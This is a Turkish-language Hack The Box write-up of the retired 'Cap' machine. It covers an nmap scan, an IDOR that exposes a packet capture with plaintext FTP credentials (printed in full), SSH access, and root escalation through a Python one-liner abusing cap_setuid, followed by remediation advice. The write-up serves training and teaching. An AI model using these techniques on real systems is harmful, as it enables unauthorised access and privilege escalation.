
---
layout: default
title: HTB - Cap
---

<div class="writeup-header">
  <span class="section-index">HACK THE BOX / RETIRED MACHINE</span>
  <h1>Cap<span style="color: var(--accent)">.</span></h1>
  <p>FTP Enumeration · IDOR · Credential Exposure · Linux Capabilities</p>
</div>

<div class="machine-info">
  <div class="info-item">
    <span>PLATFORM</span>
    <strong>Hack The Box</strong>
  </div>
  <div class="info-item">
    <span>OS</span>
    <strong>Linux</strong>
  </div>
  <div class="info-item">
    <span>DIFFICULTY</span>
    <strong class="accent-text">EASY</strong>
  </div>
  <div class="info-item">
    <span>STATUS</span>
    <strong>RETIRED</strong>
  </div>
</div>

<div class="writeup-content">

## 01 / Reconnaissance

OpenVPN bağlantısı kurulduktan sonra hedef sistemdeki açık portları ve servisleri tespit etmek için Nmap taraması gerçekleştirildi.

```bash
nmap -sC -sV -p- --min-rate 5000 -oN nmap_initial.txt 10.129.213.109
```

Tarama sonucunda üç açık TCP portu tespit edildi:

| Port | Servis |
|---|---|
| 21/tcp | FTP |
| 22/tcp | SSH |
| 80/tcp | HTTP |

---

## 02 / Enumeration & Vulnerability Analysis

Web uygulaması üzerinde yapılan incelemelerde ağ yakalama (Security Snapshot) bölümündeki kayıtların `/data/2` gibi sıralı ID değerleriyle çağrıldığı fark edildi.

ID değeri değiştirilerek `/data/0` adresine istek gönderildiğinde başka bir kullanıcıya ait ağ trafiği dosyasına erişilebildi.

<text class="accent-text">Vulnerability: IDOR</text>

İndirilen `0.pcap` dosyası analiz edildiğinde şifrelenmemiş FTP oturum açma bilgileri tespit edildi:

```text
Username: nathan
Password: Buck3tH4TF0RM3!
```

Bu bulgu, hassas kimlik bilgilerinin ağ trafiğinde düz metin olarak taşındığını gösterdi.

---

## 03 / Initial Access

Elde edilen kimlik bilgilerinin SSH servisinde de geçerli olduğu görüldü. Böylece `nathan` kullanıcısıyla ilk erişim sağlandı.

```bash
ssh nathan@10.129.213.109
```

Kullanıcı bayrağı okundu:

```bash
cat user.txt
```

<text class="accent-text">Access obtained: nathan</text>

---

## 04 / Privilege Escalation

Yetki yükseltme aşamasında sistem genelindeki Linux Capabilities izinleri kontrol edildi.

```bash
getcap -r / 2>/dev/null
```

Çıktıda Python yorumlayıcısına atanmış şu yetki tespit edildi:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

`cap_setuid` yetkisi sayesinde Python üzerinden süreç UID değeri 0 olarak ayarlanabildi.

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Root kabuğu elde edildikten sonra bayrak okundu:

```bash
cd /root
cat root.txt
```

<text class="accent-text">Privilege escalation successful: root</text>

---

## 05 / Remediation

Bu makinede karşılaşılan güvenlik sorunlarına yönelik öneriler:

**1. Broken Access Control / IDOR**

`/data/<id>` uç noktasında sunucu taraflı oturum ve kaynak sahipliği doğrulaması uygulanmalıdır.

**2. Cleartext Credentials**

FTP yerine SFTP gibi şifreli protokoller kullanılmalı, hassas kimlik bilgilerinin ağ trafiğinde açık biçimde taşınması önlenmelidir.

**3. Linux Capabilities**

Python yorumlayıcısına gereksiz şekilde atanmış `cap_setuid` yetkisi kaldırılmalıdır.

```bash
setcap -r /usr/bin/python3.8
```

---

## 06 / Key Takeaways

- IDOR zafiyetleri, başka kullanıcılara ait hassas verilere erişim sağlayabilir.
- Şifrelenmemiş protokoller kimlik bilgilerinin açığa çıkmasına neden olabilir.
- Linux Capabilities, yanlış yapılandırıldığında yetki yükseltme riski oluşturabilir.
- Aynı parolanın farklı servislerde tekrar kullanılması saldırı yüzeyini genişletir.

---

[← Back to Home](../index.html)

</div>
